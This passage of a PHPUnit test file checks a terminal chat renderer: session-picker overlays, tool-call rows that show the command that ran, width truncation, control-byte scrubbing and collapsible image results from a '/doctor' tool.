        $store = new SessionStore(':memory:');
        $store->createSession('sess-a', 'candy-code', 'test-model', null, 'Alpha');
        $store->createSession('sess-b', 'candy-code', 'test-model', null, 'Beta');

        $chat = new Chat(
            history: [Message::user('hello')],
            sessionStore: $store,
            currentSessionId: 'sess-a',
            rows: 24,
            cols: $cols,
        );

        [$opened] = $chat->update(new KeyMsg(KeyType::Char, 'r', ctrl: true));
        self::assertNotNull($opened->sessionPicker());

        return $opened;
    }

    public function testOpenSessionPickerIsCompositedOverTheFrame(): void
    {
        $out = (string) Renderer::render($this->pickerChat());

        $this->assertStringContainsString('session picker', $out);
        $this->assertStringContainsString('Alpha', $out);
        $this->assertStringContainsString('Beta', $out);
        $this->assertStringContainsString('esc close', $out);
    }

    /**
     * The picker is the widest overlay the renderer composites, so it is the
     * one that exposes both halves of the width budget: its own
     * border + padding(0, 1) wraps AROUND the width it is handed, and Veil
     * centres it against a backdrop still measured WITH its zone sentinels.
     * Get either wrong and a row runs past the terminal, which the diff
     * renderer (one logical line per physical row) turns into the
     * absolute-cursorTo row collision that Renderer::render()'s tail clip
     * exists to prevent.
     *
     * @dataProvider pickerTerminalWidths
     */
    public function testOpenSessionPickerNeverPaintsPastTheTerminalWidth(int $cols): void
    {
        $chat = $this->pickerChat($cols);

        $out = (string) Renderer::render($chat);

        foreach (explode("\n", $out) as $index => $line) {
            $this->assertLessThanOrEqual(
                $cols,
                Width::string($line),
                "line {$index} overflows a {$cols}-column terminal",
            );
        }
    }

    /** @return array<string, array{int}> */
    public static function pickerTerminalWidths(): array
    {
        return [
            '70 columns' => [70],
            '76 columns' => [76],
            '80x24 canonical' => [80],
            '100 columns' => [100],
        ];
    }

    public function testClosedSessionPickerCompositesNothing(): void
    {
        [$closed] = $this->pickerChat()->update(new KeyMsg(KeyType::Escape, ''));

        $out = (string) Renderer::render($closed);

        $this->assertStringNotContainsString('session picker', $out);
    }

    /**
     * The user-reported regression behind §3 E2: expanding a
     * finished tool call showed its OUTPUT but the row never said which
     * command produced it. Against the old renderer this fails - the finished
     * row was `🔧 tool: bash ✓ ok` and the `ls -la` only ever appeared on the
     * transient running placeholder.
     */
    public function testFinishedToolRowShowsTheCommandThatRan(): void
    {
        $chat = $this->sizedChat([$this->resultMessage(
            \SugarCraft\Code\ToolResult::ok('bash', 'a.txt', 'call_1')
                ->withDescription('bash(command: "ls -la")'),
        )]);

        $out = Renderer::render($chat);

        $this->assertStringContainsString('tool: bash', $out);
        $this->assertStringContainsString('ls -la', $out);
    }

    /**
     * The tail is drawn AFTER the status marker on purpose: markToolCalls()
     * locates the clickable row by str_contains() of the label it recorded,
     * so the un-suffixed label has to stay a verbatim prefix of the row or
     * click-to-expand would start missing rows.
     */
    public function testCommandTailIsAppendedAfterTheStatusMarkerNotBeforeIt(): void
    {
        $chat = $this->sizedChat([$this->resultMessage(
            \SugarCraft\Code\ToolResult::ok('bash', 'a.txt', 'call_1')
                ->withDescription('bash(command: "ls -la")'),
        )]);
        $theme = $chat->theme();

        $out = Renderer::render($chat);
        $label = Style::new()->foreground($theme->systemLabel)->render('🔧 tool: bash')
            . ' ' . Style::new()->foreground($theme->assistantLabel)->bold()->render('✓ ok');

        $this->assertStringContainsString($label, $out);
        $this->assertStringContainsString(
            $label . Style::new()->foreground($theme->systemLabel)->render(' — bash(command: "ls -la")'),
            $out,
        );
    }

    /** A result with no known call keeps exactly the row it always had. */
    public function testToolRowWithoutADescriptionIsUnchanged(): void
    {
        $chat = $this->sizedChat([$this->resultMessage(
            \SugarCraft\Code\ToolResult::ok('bash', 'a.txt', 'call_1'),
        )]);
        $theme = $chat->theme();

        $out = Renderer::render($chat);

        $this->assertStringContainsString(
            Style::new()->foreground($theme->systemLabel)->render('🔧 tool: bash')
                . ' ' . Style::new()->foreground($theme->assistantLabel)->bold()->render('✓ ok'),
            $out,
        );
        $this->assertStringNotContainsString('—', $out);
    }

    /**
     * The tail is model-authored text on a row sugar-core repaints by
     * absolute position, so it must never push the row past the terminal.
     */
    public function testCommandTailIsTruncatedToTheTerminalWidth(): void
    {
        $cols = 60;
        $chat = $this->sizedChat(
            [$this->resultMessage(
                \SugarCraft\Code\ToolResult::ok('bash', 'done', 'call_1')
                    ->withDescription('bash(command: "' . str_repeat('very-long-argument ', 20) . '")'),
            )],
            $cols,
        );

        $out = Renderer::render($chat);

        $rows = array_values(array_filter(
            explode("\n", $out),
            static fn(string $line): bool => str_contains($line, 'tool: bash'),
        ));

        $this->assertCount(1, $rows, 'the tail must stay on the one row it belongs to');
        $this->assertLessThanOrEqual($cols, Width::string($rows[0]));
    }

    /**
     * Raw ESC in a model-authored description would forge SGR straight onto
     * the terminal wire, exactly as the rest of this renderer's untrusted
     * strings are guarded against.
     */
    public function testCommandTailIsScrubbedOfControlBytes(): void
    {
        $chat = $this->sizedChat([$this->resultMessage(
            \SugarCraft\Code\ToolResult::ok('bash', 'done', 'call_1')
                ->withDescription("bash(command: \"\x1b[31mred\x07\")"),
        )]);

        $out = Renderer::render($chat);

        $this->assertStringContainsString('red', $out);
        $this->assertStringNotContainsString("\x1b[31m", $out);
        $this->assertStringNotContainsString("\x07", $out);
    }

    /**
     * A tail so squeezed it could only show a couple of columns of the
     * command is not worth the status marker's breathing room.
     */
    public function testNoTailIsDrawnWhenTheRowHasNoRoomForOne(): void
    {
        $chat = $this->sizedChat(
            [$this->resultMessage(
                \SugarCraft\Code\ToolResult::ok(str_repeat('n', 40), 'done', 'call_1')
                    ->withDescription('ls -la'),
            )],
            26,
        );

        $out = Renderer::render($chat);

        $this->assertStringNotContainsString('ls -la', $out);
    }

    // =========================================================================
    // Image-bearing tool results: caption + collapse (§9 E3 read
    // through §1 E5). User-reported: `/doctor` "shows just a big green box for
    // output, nothing else, not collapsable or expandable" - the swatch was
    // painted unconditionally, at up to a full viewport of rows, so it evicted
    // its own tool row from the tail-clipped transcript AND ignored Ctrl+O.
    // =========================================================================

    /** A real, decodable PNG — sugar-image refuses anything it cannot decode. */
    private function pngBytes(int $width = 20, int $height = 10): string
    {
        $gd = imagecreatetruecolor($width, $height);
        imagefilledrectangle($gd, 0, 0, $width - 1, $height - 1, (int) imagecolorallocate($gd, 46, 160, 74));
        ob_start();
        imagepng($gd);

        return (string) ob_get_clean();
    }

    /** The shape `/doctor` produces: a summary string plus a capability swatch. */
    private function doctorChat(?\SugarCraft\Image\Mosaic $mosaic, ?string $bytes = null, int $rows = 40): Chat
    {
        if (!\extension_loaded('gd')) {
            $this->markTestSkipped('sugar-image decodes images through ext-gd');
        }

        return new Chat(
            history: [$this->resultMessage(new \SugarCraft\Code\ToolResult(
                name: 'doctor',
                result: 'Detected pixel-graphics protocol: sixel.',
                id: 'call_img',
                imageBytes: $bytes ?? $this->pngBytes(),
                imageProtocol: 'sixel',
            ))],
            rows: $rows,
            cols: 80,
            mosaic: $mosaic,
        );
    }

    /**
     * The step-defining regression: collapsed, the picture is replaced by a
     * one-line affordance, and the tool row plus the result's own summary -
     * the picture's only caption - are both on screen.
     */
    public function testCollapsedImageResultShowsItsRowCaptionAndExpandAffordance(): void
    {
        $out = Renderer::render($this->doctorChat(\SugarCraft\Image\Mosaic::halfBlock()));

        $this->assertStringContainsString('tool: doctor', $out);
        $this->assertStringContainsString('Detected pixel-graphics protocol: sixel.', $out);
        $this->assertStringContainsString('image hidden (ctrl+o)', $out);
        $this->assertStringNotContainsString('▀', $out, 'a collapsed picture must not be painted at all');
    }

    /** The affordance answers "how big" and "with what", the swatch's whole point. */
    public function testCollapsedImageNoticeNamesTheSourceDimensionsAndProtocol(): void
    {
        $out = Renderer::render($this->doctorChat(\SugarCraft\Image\Mosaic::halfBlock()));

        $this->assertStringContainsString('20×10 sixel image hidden (ctrl+o)', $out);
    }

    /**
     * Ctrl+O (and the click zone that shares its key, §8 E5) now actually
     * reaches the picture: expanding paints it and drops the affordance.
     * '▀' re-verified vs sugar-image e5f60c4f6 (CL-3) — opaque fixture,
     * both-opaque branch, unchanged by the transparency fix.
     */
    public function testExpandingAnImageResultPaintsThePictureAndDropsTheAffordance(): void
    {
        $chat = $this->doctorChat(\SugarCraft\Image\Mosaic::halfBlock())->toggleToolOutput('call_img');

        $out = Renderer::render($chat);

        $this->assertStringContainsString('▀', $out, 'half-block cells must be visible once expanded');
        $this->assertStringNotContainsString('image hidden (ctrl+o)', $out);
        $this->assertStringContainsString('Detected pixel-graphics protocol: sixel.', $out);
    }

    /** A collapsed picture is never decoded, so it never reaches the image layer. */
    public function testCollapsedPixelGraphicsImageRegistersNoPlacement(): void
    {
        $chat = $this->doctorChat(\SugarCraft\Image\Mosaic::sixel());

        $this->assertSame([], Renderer::renderView($chat)->images);
        $this->assertNotSame([], Renderer::renderView($chat->toggleToolOutput('call_img'))->images);
    }

    /**
     * The reported failure mode itself: a tall source is budgeted the whole
     * viewport minus two rows, so painting it unconditionally pushed the tool
     * row - and everything else - off the tail-clipped transcript.
     */
    public function testATallImageNoLongerEvictsItsOwnToolRow(): void
    {
        $out = Renderer::render($this->doctorChat(\SugarCraft\Image\Mosaic::halfBlock(), $this->pngBytes(16, 1600), 12));

        $this->assertStringContainsString('tool: doctor', $out);
        $this->assertStringContainsString('image hidden (ctrl+o)', $out);
    }

    /**
     * With no probed protocol expanding could only ever reveal nothing, so the
     * affordance would be a promise the renderer cannot keep - the caption
     * still carries the result.
     */
    public function testImageResultWithoutAMosaicOffersNoExpandAffordance(): void
    {
        $out = Renderer::render($this->doctorChat(null));

        $this->assertStringContainsString('tool: doctor', $out);
        $this->assertStringContainsString('Detected pixel-graphics protocol: sixel.', $out);
        $this->assertStringNotContainsString('image hidden (ctrl+o)', $out);
    }

    /** Unreadable bytes cost the dimensions, not the row. */
    public function testCollapsedImageNoticeOmitsDimensionsItCannotRead(): void
    {
        $out = Renderer::render($this->doctorChat(\SugarCraft\Image\Mosaic::halfBlock(), 'definitely-not-a-png'));

        $this->assertStringContainsString('sixel image hidden (ctrl+o)', $out);
        $this->assertStringNotContainsString('×', $out);
    }

    /** A text-only success keeps §1 E5's hide-the-body policy untouched. */
    public function testTextOnlySuccessBodyIsStillHiddenWhenCollapsed(): void
    {
        $chat = $this->sizedChat([$this->resultMessage(
            \SugarCraft\Code\ToolResult::ok('grep', "alpha\nbeta", 'call_1'),
        )]);

        $out = Renderer::render($chat);

        $this->assertStringNotContainsString('alpha', $out);
        $this->assertStringContainsString('2 lines hidden (ctrl+o)', $out);
    }
}
